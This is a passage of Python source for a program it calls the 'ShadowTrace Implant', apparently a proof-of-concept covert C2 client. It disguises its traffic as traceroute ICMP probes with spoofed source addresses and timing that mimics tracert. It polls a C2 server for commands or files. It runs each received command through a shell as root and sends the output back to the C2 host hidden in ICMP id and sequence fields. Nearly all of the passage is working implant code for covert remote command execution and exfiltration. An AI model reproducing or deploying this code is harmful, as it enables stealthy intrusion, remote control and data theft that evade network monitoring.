        ttl_end = self.real_base + hop_end + 1
        for slot in range(k_end + 1, hop_end * 3 + 3):
            self._send_pad(ttl_end, label=f"run {r} pad slot {slot}")
        m_ttl = self.real_base + hop_end + 2          # full run -> TTL 30
        for burst in range(1, MARKER_BURST + 1):
            resp = self._send_pad(m_ttl, label=f"run {r} marker {burst}/{MARKER_BURST}")
            if burst == 1 and resp is not None:
                log("TRACE", f"Run {r} traceroute 'complete' (Echo Reply at "
                             f"TTL {m_ttl}).", C.CYAN)
        return True

    # ---- downloader mode (frozen semantics; flat pos buffer) ----

    def _flush_dl(self) -> None:
        """Incremental in-order write (frozen rule: range(total) only;
        chunks past the file end are never written).  Flat pos buffer."""
        d = self._dl
        while d["next_chunk"] < d["total"]:
            chunk = self.rx.get(d["next_chunk"])
            if chunk is None:
                return
            rem = d["size"] - d["pos"]
            take = chunk if len(chunk) <= rem else chunk[:rem]
            if take:
                d["fh"].write(take)
                d["md5"].update(take)
                d["pos"] += len(take)
                d["fh"].flush()
            d["next_chunk"] += 1
            if d["size"] > 0 and d["pos"] >= d["size"]:
                break

    def _finish_dl(self) -> str:
        d = self._dl
        got = d["md5"].hexdigest()
        complete = d["pos"] == d["size"] and d["next_chunk"] >= d["total"]
        try:
            d["fh"].flush()
        except Exception:
            pass
        try:
            d["fh"].close()
        except Exception:
            pass
        self._dl = None
        if complete and got == d["want"]:
            log("DLV", f"DL verified: '{d['name']}' {d['size']}B md5={got[:12]}... OK", C.GREEN)
            return f"DL done {d['size']} bytes md5={got}"
        status = "short" if d["pos"] != d["size"] else "mismatch"
        log("DLV", f"DL CORRUPT ({status}): got md5={got} want={d['want']} "
                      f"({d['pos']}/{d['size']}B) '{d['name']}' (file kept)", C.RED)
        return f"DL corrupt got={got} want={d['want']} ({d['pos']}/{d['size']}B)"

    # ---- Upstream: DATA walk + FIN (sec 3.1 steps 4/5) ----

    def _upstream_transfer(self, result: bytes) -> bool:
        words = [result[i:i + UP_WORD_SIZE].ljust(UP_WORD_SIZE, b"\x00")
                 for i in range(0, len(result), UP_WORD_SIZE)]
        if not words:
            words = [b"\x00\x00"]
        if len(words) > POS_SPACE - 1:
            log("SES", f"Result too large for the 14bit word space "
                       f"({len(words)} words); truncating to {POS_SPACE - 1}.", C.RED)
            words = words[:POS_SPACE - 1]
        w = len(words)
        stream = b"".join(words)
        tag = xfer_tag(stream)
        n_runs = (w - 1) // self.cpw + 1
        log("TX", f"Upstream: {w} x 2B words -> {n_runs} run(s) -> {self.c2_ip}", C.GREEN)
        for r in range(n_runs):
            # every upstream run is a complete traceroute of its own
            self._phase1_real_probes(label=f"Upstream run {r} prefix")
            if not self._upstream_run(r, words, w, tag):
                return False
        return True

    def _upstream_run(self, r: int, words: list, w: int, tag: int) -> bool:
        """
        One upstream run: DATA probes carrying their DECLARED global word
        position (id.pos) and the 2B word (seq) -- sequential in-flight 1 as
        a mimicry discipline (timing engine, frozen); each probe waits
        for its quote-fidelity TE, retransmits are idempotent overwrites,
        UP_ATTEMPTS losses on one position = clean abort.  The final run
        ends with the FIN probe [FIN|w] (seq = tag); its hop is completed
        with 0xDEAD pads and closed by the marker row (TTL 30 for a full
        run, right after the FIN hop otherwise).
        """
        lo = r * self.cpw
        hi = min(lo + self.cpw, w)
        prev_hop = None
        for p in range(lo, hi):
            k = p % self.cpw
            hop = k // 3
            ttl = self.real_base + hop + 1
            if prev_hop is not None and hop != prev_hop:
                self._hop_cooldown()
            prev_hop = hop
            expected = self._spoof(hop)
            icmp_id = encode_id(FLAG_DATA, p)
            seq = struct.unpack(">H", words[p])[0]     # words = the full list
            te_pred = self._te_pred(expected, icmp_id, seq)
            confirmed = False
            for attempt in range(1, UP_ATTEMPTS + 1):
                if attempt > 1:
                    log("TX", f"Upstream word pos={p} resend ({attempt}/{UP_ATTEMPTS})",
                        C.YELLOW)
                kind, pkt = self._send_wait(ttl, icmp_id, seq, te_pred,
                                            label=f"up word pos={p}")
                if kind == "TE":
                    confirmed = True
                    log("TRACE", f"   up word pos={p}: confirmed in "
                                 f"{self._last_rtt * 1000:.2f}ms", C.BLUE)
                    break
                if kind == "ECHO":
                    log("TRACE", f"   up word pos={p}: Echo Reply from {pkt[IP].src} "
                                 f"(not a Time Exceeded, ignored)", C.BLUE)
            if not confirmed:
                log("TRACE", f"Upstream word pos={p} lost {UP_ATTEMPTS}x. "
                             f"Clean abort (sec 3.3).", C.RED)
                return False
        if hi < w:
            # full non-final run: marker row lands on TTL 30 automatically
            m_ttl = self.real_base + self.walk_hops + 1
            for burst in range(1, MARKER_BURST + 1):
                resp = self._send_pad(m_ttl, label=f"up run {r} marker {burst}/{MARKER_BURST}")
                if burst == 1 and resp is not None:
                    log("TRACE", f"Upstream run {r} traceroute 'complete' "
                                 f"(Echo Reply at TTL {m_ttl}).", C.CYAN)
            return True
        # ---- final run: FIN + pads + marker ----
        k_fin = (w % self.cpw) or self.cpw      # slot after the last word
        hop_fin = k_fin // 3
        ttl_fin = self.real_base + hop_fin + 1  # <= 30 (full run -> TTL 30)
        f_id = encode_id(FLAG_FIN, w)
        te_pred = self._te_pred(self._spoof(hop_fin), f_id, tag)
        delivered = False
        for attempt in range(1, UP_ATTEMPTS + 1):
            if attempt > 1:
                log("TX", f"FIN resend ({attempt}/{UP_ATTEMPTS})", C.YELLOW)
            kind, pkt = self._send_wait(ttl_fin, f_id, tag, te_pred,
                                        label=f"FIN w={w} tag=0x{tag:04x}")
            if kind == "TE":
                log("TRACE", f"   FIN: TE (quote mirror) in "
                             f"{self._last_rtt * 1000:.2f}ms -- transfer delivered", C.BLUE)
                delivered = True
                break
            if kind == "ECHO":
                # The server deletes the session exactly when it processed
                # the FIN; an Echo Reply therefore means "no session" = the
                # FIN was consumed (its TE may have been lost).
                log("TRACE", f"   FIN: Echo Reply from {pkt[IP].src} (server session "
                             f"closed) -> treated as delivered", C.BLUE)
                delivered = True
                break
        if not delivered:
            log("TRACE", f"FIN unconfirmed after {UP_ATTEMPTS} attempts. "
                         f"Upload failed.", C.RED)
            return False
        for slot in range(k_fin + 1, hop_fin * 3 + 3):
            self._send_pad(ttl_fin, label=f"fin pad slot {slot}")
        if k_fin < self.cpw:
            m_ttl = self.real_base + hop_fin + 2
            for burst in range(1, MARKER_BURST + 1):
                resp = self._send_pad(m_ttl, label=f"fin marker {burst}/{MARKER_BURST}")
                if burst == 1 and resp is not None:
                    log("TRACE", f"Upstream traceroute 'complete' (Echo Reply at "
                                 f"TTL {m_ttl}).", C.CYAN)
        return True

    # ---- Command execution ----

    def execute_command(self, command: str) -> bytes:
        log("EXEC", f"Executing: {C.BOLD}{command[:80]}{C.RESET}", C.YELLOW)
        print(f"  {C.YELLOW}{'─'*50}{C.RESET}")
        try:
            result = subprocess.run(
                command, shell=True, capture_output=True, text=True, timeout=15)
            output = result.stdout
            if result.stderr:
                output += "\n[STDERR]\n" + result.stderr
            print(output.rstrip()[:400])
        except subprocess.TimeoutExpired:
            output = "TIMEOUT: command took too long"
            print(f"  {C.RED}{output}{C.RESET}")
        except Exception as e:
            output = f"ERROR: {e}"
            print(f"  {C.RED}{output}{C.RESET}")
        print(f"  {C.YELLOW}{'─'*50}{C.RESET}")
        self.stats["commands_exec"] += 1
        return output.encode("utf-8")

    # ---- Main session loop ----

    def run_session(self):
        self.stats["sessions"] += 1
        n = self.stats["sessions"]
        log("SES", f"{'='*60}", C.BOLD)
        log("SES", f"Session #{n} -> {self.c2_ip}", C.BOLD)

        # phase-1 startup sweep (also run 0's traceroute prefix)
        self._phase1_real_probes()

        poll = self._poll_badge()
        if poll is None:
            log("SES", "No C2 answer on the badge poll (3 timeouts). "
                       "Quiet abort (retry on next poll).", C.RED)
            return
        if not isinstance(poll, tuple):      # "ECHO": queue empty -> idle
            # idle: complete the destination-discovery row (3 Echo Replies,
            # sec 6 rule 7), then wait for the next poll.
            ttl = self.real_base + 1
            for i in (1, 2):
                self._send_pad(ttl, label=f"idle pad {i}/2")
            log("SES", "Idle: queue empty at C2; traceroute completed at the "
                       "destination.", C.CYAN)
            return

        if not self._absorb_chunk0(extract_inner_payload(poll[1])):
            log("SES", "Bad transfer header. Clean abort.", C.RED)
            return
        mode, name, size, md5hex, total = self.meta

        complete = all(p in self.rx for p in range(total))
        front = 0
        while front in self.rx:
            front += 1
        if complete:
            # downstream already finished (upload retry after an abort):
            # complete the badge row, reuse the cached result.
            log("TRACE", "Downstream already complete (resume: upload retry).", C.BLUE)
            self._badge_row_fill(total)
        else:
            if not self._downstream_transfer(total):
                if mode == "DL":
                    written = self._dl["pos"] if self._dl else 0
                    log("SES", f"DL paused at {written}/{size}B written to "
                               f"'{name}' (resume on next poll).", C.RED)
                else:
                    log("SES", "Downstream incomplete; state kept "
                               "(resume on next poll).", C.RED)
                return

        if mode == "CMD":
            if self._pending_result is None:
                # chunk 0 = the EXEC header; the body is chunks 1..total-1
                # sliced to the declared size (sec 3.2 header accounting).
                data = b"".join(self.rx[p] for p in range(1, total))[:size]
                command = data.decode("utf-8", errors="replace").rstrip("\x00")
                runs = (total + self.cpw - 1) // self.cpw
                log("TRACE", f"Command assembled ({total - 1} body chunks + header, "
                             f"{runs} run(s)): "
                             f"{C.BOLD}{command[:80]}{C.RESET}", C.CYAN)
                self._pending_result = self.execute_command(command)
            result = self._pending_result
        else:  # DL
            if self._pending_result is None:
                self._pending_result = self._finish_dl()
            result = self._pending_result.encode("utf-8")

        if self._upstream_transfer(result):
            log("SES", f"Session #{n} complete.", C.BOLD)
        else:
            log("SES", f"Session #{n}: upload failed (result cached; "
                       f"retry on next poll).", C.RED)

    def run(self):
        if os.geteuid() != 0:
            print(f"{C.RED}[ERROR] Root privileges required (sudo){C.RESET}")
            sys.exit(1)

        conf.verb = 0
        print(f"\n{C.CYAN}{BANNER_ART}{C.RESET}")
        print(f"{C.BOLD}{C.CYAN}ShadowTrace Implant (Client, quote-carrier PoC){C.RESET}")
        print(f"  C2 Server      : {self.c2_ip}")
        print(f"  Real hops      : {self.real_hops} (argument, destination-inclusive; "
              f"real_base {self.real_base}, walk hops {self.walk_hops}, "
              f"phase-2 starts TTL {self.real_base + 1})")
        print(f"  Poll interval  : {self.poll_interval}s")
        print(f"  Carrier        : ICMP.id=[flag 2|pos 14] + ICMP.seq per flag "
              f"(down = TE quote payload {DOWN_CHUNK_SIZE}B; up = 2B words + FIN tag)")
        print(f"  Run            : tracert -h {MAX_HOPS} complete form; "
              f"{self.cpw} positions/run (pos continuous across runs)")
        print(f"  Spoof sources  : cyclic /24 from octet "
              f"{self._cands[0] if self._cands else '?'} ({len(self._cands)} candidates, "
              f"wrap-safe, no clamp)")
        print(f"  Probe shape    : 92B / payload 00x64 / IP.id kernel +1 counter "
              f"(guard 12) / PAD seq monotonic")
        print(f"  Timing         : sequential probes -- reply | {TRACERT_TIMEOUT_S:.1f}s on "
              f"{TRACERT_TICK_S*1000:.0f}ms-tick deadline (<{TRACERT_TICK_S*1000:.0f}ms after reply), "
              f"cool-down {TRACERT_COOLDOWN_S*1000:.0f}ms - last RTT")
        print(f"  Sniffer        : session-shared AsyncSniffer (one per process; guard 11)")
        print(f"  FIN            : [FIN|w] + md5-short 16bit integrity tag\n")

        log("CLI", "ShadowTrace implant running (quote-carrier; "
                   "default quiet, --debug = legacy log). Ctrl+C to stop.", C.CYAN)

        # one persistent L3 send socket for the whole process (guard 11)
        self._l3sock = conf.L3socket()
        self._sniffer_start()
        try:
            while True:
                try:
                    self.run_session()
                    log("WAIT", f"Next session in {self.poll_interval}s ...", C.RESET)
                    time.sleep(self.poll_interval)
                except KeyboardInterrupt:
                    log("EXIT", "Stopped by user.", C.RED)
                    break
        finally:
            self._sniffer_stop()


def parse_args(argv: list[str]):
    c2_ip = None
    real_hops = None
    interval = 5.0
    exclude: set[int] = set()
    i = 0
    while i < len(argv):
        a = argv[i]
        if a == "--spoof-exclude":
            i += 1
            if i >= len(argv):
                print("ERROR: --spoof-exclude needs an octet list (e.g. 2,7)", C.RED)
                sys.exit(1)
            try:
                exclude = {int(o) for o in argv[i].split(",") if o.strip() != ""}
            except ValueError:
                print("ERROR: --spoof-exclude octets must be integers", C.RED)
                sys.exit(1)
        elif c2_ip is None:
            c2_ip = a
        elif real_hops is None:
            real_hops = int(a)
        else:
            interval = float(a)
        i += 1
    if c2_ip is None or real_hops is None:
        return None
    return c2_ip, real_hops, interval, frozenset(exclude)


if __name__ == "__main__":
    set_debug("--debug" in sys.argv[1:])
    argv = [a for a in sys.argv[1:] if a not in ("--debug", "--quiet")]
    parsed = parse_args(argv)
    if parsed is None:
        print(f"Usage: sudo python3 {sys.argv[0]} <C2_SERVER_IP> <REAL_HOPS> "
              f"[POLL_INTERVAL_SEC] [--debug] [--spoof-exclude octets]")
        print(f"  e.g.: sudo python3 {sys.argv[0]} 192.168.1.100 3 5")
        print(f"  <REAL_HOPS>: destination-inclusive hop count client -> C2 "
              f"(= traceroute output line count = real routers + 1; "
              f"use traceroute beforehand).  1..{MAX_HOPS - 1}.")
        print(f"  --spoof-exclude: /24 4th octets the spoof cycle must skip "
              f"(comma separated; must match the server)")
        print(f"  --debug: legacy full-verbose log (default is quiet: result lines only)")
        print(f"  SPECIFICATION.md: quote-carrier PoC design "
              f"(no nonce/fb/BOUND/REWIND; run = tracert -h 30 complete form)")
        sys.exit(1)

    c2_ip, real_hops, interval, exclude = parsed
    ShadowTraceClient(c2_ip, real_hops, poll_interval=interval,
                      spoof_exclude=exclude).run()
